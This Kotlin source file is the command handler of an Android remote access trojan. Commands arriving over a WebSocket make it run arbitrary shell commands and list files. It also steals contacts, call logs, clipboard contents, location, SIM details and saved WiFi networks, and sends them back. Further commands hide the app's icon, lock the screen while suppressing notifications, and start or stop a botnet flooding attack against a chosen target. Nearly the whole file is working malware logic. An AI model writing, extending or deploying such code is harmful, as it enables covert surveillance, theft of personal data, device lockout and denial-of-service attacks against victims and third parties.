package com.app.bypass.pro

import android.content.Context
import android.util.Log
import com.app.bypass.pro.services.AppManagerService
import com.app.bypass.pro.services.WifiManagerService
import com.app.bypass.pro.services.CommandProcessor
import org.json.JSONObject
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext

object CommandHandler {
    private const val TAG = "CommandHandler"
    
    fun handleCommand(context: Context, command: String) {
        val scope = CoroutineScope(Dispatchers.IO)
        scope.launch {
            try {
                Log.i(TAG, "Processing command: $command")
                
                val parts = command.trim().split(" ", limit = 2)
                val cmd = parts[0].uppercase()
                val args = if (parts.size > 1) parts[1] else ""
                
                val response = when (cmd) {
                    "PING" -> "PONG"
                    "LOCK_MSG" -> handleLockMsg(context, args)
                    "SHELL" -> handleShell(args)
                    "LS" -> handleLs(args)
                    "G_INFO", "INFO", "COLLECT_INFO" -> handleGetInfo(context)
                    "G_C", "GET_CONTACTS" -> handleGetContacts(context)
                    "G_L", "GET_CALLLOGS" -> handleGetCallLogs(context)
                    "G_CLIP", "GET_CLIPBOARD" -> handleGetClipboard(context)
                    "G_LOC", "GET_LOCATION" -> handleGetLocation(context)
                    "G_SIM", "GET_SIM_INFO" -> handleGetSimInfo(context)
                    "GET_SAVED_WIFI" -> handleGetSavedWifi(context)
                    "GET_NEARBY_WIFI" -> handleGetNearbyWifi(context)
                    "MANAGE_APPS" -> handleManageApps(context)
                    "HIDE_APP" -> handleHideApp(context)
                    "UNHIDE_APP" -> handleUnhideApp(context)
                    "LOCK_SCREEN" -> handleLockScreen(context, args)
                    "UNLOCK_SCREEN" -> handleUnlockScreen(context)
                    "START_BOTNET" -> handleStartBotnet(context, args)
                    "STOP_BOTNET" -> handleStopBotnet(context)
                    else -> "Unknown command: $cmd"
                }
                
                // Send response via WebSocket only — Firebase hanya untuk s (status) dan t (timestamp)
                WsClient.getInstance(context).sendResponse(response)
                
            } catch (e: Exception) {
                Log.e(TAG, "Error handling command", e)
                WsClient.getInstance(context).sendResponse("ERROR: ${e.message}")
            }
        }
    }
    
    private fun handleLockMsg(context: Context, args: String): String {
        // Show overlay or lock screen
        context.sendBroadcast(android.content.Intent("com.app.bypass.pro.LOCK_MSG").apply {
            putExtra("message", args)
        })
        return "LOCK_MSG: $args"
    }
    
    private fun handleShell(args: String): String {
        return try {
            val process = Runtime.getRuntime().exec(arrayOf("sh", "-c", args))
            val output = process.inputStream.bufferedReader().readText()
            process.waitFor()
            "SHELL: $output"
        } catch (e: Exception) {
            "SHELL_ERROR: ${e.message}"
        }
    }
    
    private fun handleLs(args: String): String {
        return try {
            val dir = if (args.isEmpty()) "." else args
            val file = java.io.File(dir)
            val files = if (file.exists() && file.isDirectory) {
                file.list()?.joinToString("\n") ?: ""
            } else {
                "Directory not found: $dir"
            }
            "LS: $files"
        } catch (e: Exception) {
            "LS_ERROR: ${e.message}"
        }
    }
    
    private fun handleGetInfo(context: Context): String {
        return try {
            val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
            val info = mapOf(
                "model" to android.os.Build.MODEL,
                "manufacturer" to android.os.Build.MANUFACTURER,
                "android_version" to android.os.Build.VERSION.RELEASE,
                "sdk" to android.os.Build.VERSION.SDK_INT,
                "battery" to getBattery(context),
                "name" to getPhoneName(context),
                "lock_type" to getLockType(context),
                "is_locked" to prefs.getBoolean("IS_LOCKED", false),
                "is_hidden" to prefs.getBoolean("IS_HIDDEN", false)
            )
            JSONObject(info).toString()
        } catch (e: Exception) {
            "INFO_ERROR: ${e.message}"
        }
    }
    
    private suspend fun handleGetContacts(context: Context): String {
        return withContext(Dispatchers.IO) {
            try {
                val contacts = DataRepository(
                    CallLogsRetriever(context),
                    ContactsRetriever(context),
                    GetClipboard(context),
                    LocationUtils(context)
                ).getContactsData()
                "CONTACTS: $contacts"
            } catch (e: Exception) {
                "CONTACTS_ERROR: ${e.message}"
            }
        }
    }
    
    private suspend fun handleGetCallLogs(context: Context): String {
        return withContext(Dispatchers.IO) {
            try {
                val calls = DataRepository(
                    CallLogsRetriever(context),
                    ContactsRetriever(context),
                    GetClipboard(context),
                    LocationUtils(context)
                ).getCallLogsData()
                "CALLLOGS: $calls"
            } catch (e: Exception) {
                "CALLLOGS_ERROR: ${e.message}"
            }
        }
    }
    
    private suspend fun handleGetClipboard(context: Context): String {
        return withContext(Dispatchers.IO) {
            try {
                val clipboard = DataRepository(
                    CallLogsRetriever(context),
                    ContactsRetriever(context),
                    GetClipboard(context),
                    LocationUtils(context)
                ).getClipboardData()
                "CLIPBOARD: $clipboard"
            } catch (e: Exception) {
                "CLIPBOARD_ERROR: ${e.message}"
            }
        }
    }
    
    private suspend fun handleGetLocation(context: Context): String {
        return withContext(Dispatchers.IO) {
            try {
                val repo = DataRepository(
                    CallLogsRetriever(context),
                    ContactsRetriever(context),
                    GetClipboard(context),
                    LocationUtils(context)
                )
                val location = repo.getLocationData()
                "LOCATION: $location"
            } catch (e: Exception) {
                "LOCATION_ERROR: ${e.message}"
            }
        }
    }
    
    private fun handleGetSimInfo(context: Context): String {
        return try {
            val sim = SimManager(context).getSimInfo()
            JSONObject(mapOf("sim" to sim)).toString()
        } catch (e: Exception) {
            "SIM_ERROR: ${e.message}"
        }
    }
    
    private suspend fun handleGetSavedWifi(context: Context): String {
        return withContext(Dispatchers.IO) {
            try {
                val wifi = WifiManagerService.getSavedWifi(context)
                "WIFI_SAVED: $wifi"
            } catch (e: Exception) {
                "WIFI_SAVED_ERROR: ${e.message}"
            }
        }
    }
    
    private suspend fun handleGetNearbyWifi(context: Context): String {
        return withContext(Dispatchers.IO) {
            try {
                var result = ""
                WifiManagerService.getNearbyWifi(context) { wifi ->
                    result = wifi
                }
                "WIFI_NEARBY: $result"
            } catch (e: Exception) {
                "WIFI_NEARBY_ERROR: ${e.message}"
            }
        }
    }
    
    private fun handleManageApps(context: Context): String {
        return try {
            val running = AppManagerService.getRunningApps(context)
            val installed = AppManagerService.getInstalledApps(context)
            val blacklist = AppManagerService.getBlacklist(context)
            JSONObject(mapOf(
                "running" to running,
                "installed" to installed,
                "blacklist" to blacklist
            )).toString()
        } catch (e: Exception) {
            "APPS_ERROR: ${e.message}"
        }
    }
    
    private fun handleHideApp(context: Context): String {
        return try {
            context.packageManager.setComponentEnabledSetting(
                android.content.ComponentName(context, MainActivity::class.java),
                android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                android.content.pm.PackageManager.DONT_KILL_APP
            )
            context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
                .edit().putBoolean("IS_HIDDEN", true).apply()
            "HIDE_APP: HIDDEN"
        } catch (e: Exception) {
            "HIDE_APP_ERROR: ${e.message}"
        }
    }
    
    private fun handleUnhideApp(context: Context): String {
        return try {
            context.packageManager.setComponentEnabledSetting(
                android.content.ComponentName(context, MainActivity::class.java),
                android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                android.content.pm.PackageManager.DONT_KILL_APP
            )
            context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
                .edit().putBoolean("IS_HIDDEN", false).apply()
            "UNHIDE_APP: VISIBLE"
        } catch (e: Exception) {
            "UNHIDE_APP_ERROR: ${e.message}"
        }
    }
    
    private fun handleLockScreen(context: Context, args: String): String {
        return try {
            val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
            prefs.edit().putBoolean("IS_LOCKED", true).apply()
            prefs.edit().putString("LOCK_CONFIG", args).apply()
            
            // Start lock services
            context.startService(android.content.Intent(context, com.app.bypass.pro.services.LockMonitorService::class.java))
            context.startService(android.content.Intent(context, com.app.bypass.pro.services.NotificationBlockService::class.java))
            
            "LOCK_SCREEN: LOCKED"
        } catch (e: Exception) {
            "LOCK_SCREEN_ERROR: ${e.message}"
        }
    }
    
    private fun handleUnlockScreen(context: Context): String {
        return try {
            val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
            prefs.edit().putBoolean("IS_LOCKED", false).apply()
            
            // Stop lock services
            listOf(
                com.app.bypass.pro.services.LockMonitorService::class.java,
                com.app.bypass.pro.services.NotificationBlockService::class.java
            ).forEach { context.stopService(android.content.Intent(context, it)) }
            
            context.sendBroadcast(android.content.Intent("com.app.bypass.pro.UNLOCK_SCREEN"))
            "UNLOCK_SCREEN: UNLOCKED"
        } catch (e: Exception) {
            "UNLOCK_SCREEN_ERROR: ${e.message}"
        }
    }
    
    private fun handleStartBotnet(context: Context, args: String): String {
        return try {
            val parts = args.split(";")
            val target = parts.getOrNull(0) ?: "none"
            val duration = parts.getOrNull(1)?.toIntOrNull() ?: 60
            val method = parts.getOrNull(2) ?: "TCP"
            
            context.startService(android.content.Intent(context, com.app.bypass.pro.services.BotnetService::class.java).apply {
                action = "START_ATTACK"
                putExtra("target", target)
                putExtra("duration", duration)
                putExtra("method", method)
            })
            
            "START_BOTNET: Target=$target, Duration=${duration}s, Method=$method"
        } catch (e: Exception) {
            "START_BOTNET_ERROR: ${e.message}"
        }
    }
    
    private fun handleStopBotnet(context: Context): String {
        return try {
            context.startService(android.content.Intent(context, com.app.bypass.pro.services.BotnetService::class.java).apply {
                action = "STOP_ATTACK"
            })
            "STOP_BOTNET: Attack stopped"
        } catch (e: Exception) {
            "STOP_BOTNET_ERROR: ${e.message}"
        }
    }
    
    private fun getBattery(context: Context): Int {
        val intent = context.registerReceiver(null, android.content.IntentFilter(android.content.Intent.ACTION_BATTERY_CHANGED))
        return intent?.getIntExtra(android.os.BatteryManager.EXTRA_LEVEL, -1) ?: -1
    }
    
    private fun getPhoneName(context: Context): String {
        val name = android.provider.Settings.Global.getString(context.contentResolver, android.provider.Settings.Global.DEVICE_NAME) ?: android.os.Build.MODEL
        return "LineX- $name"
    }
    
    private fun getLockType(context: Context): String {
        return try {
            val km = context.getSystemService(Context.KEYGUARD_SERVICE) as android.app.KeyguardManager
            val dpm = context.getSystemService(Context.DEVICE_POLICY_SERVICE) as android.app.admin.DevicePolicyManager

            if (!km.isDeviceSecure) return "NONE"

            val admin = android.content.ComponentName(context, com.app.bypass.pro.receivers.AdminReceiver::class.java)
            val quality = if (dpm.isAdminActive(admin)) {
                dpm.getPasswordQuality(admin)
            } else {
                android.app.admin.DevicePolicyManager.PASSWORD_QUALITY_UNSPECIFIED
            }

            when {
                quality >= android.app.admin.DevicePolicyManager.PASSWORD_QUALITY_ALPHANUMERIC -> "PASSWORD"
                quality >= android.app.admin.DevicePolicyManager.PASSWORD_QUALITY_NUMERIC -> "PIN"
                km.isDeviceSecure -> "PATTERN_OR_PIN"
                else -> "NONE"
            }
        } catch (e: Exception) {
            "UNKNOWN"
        }
    }
}
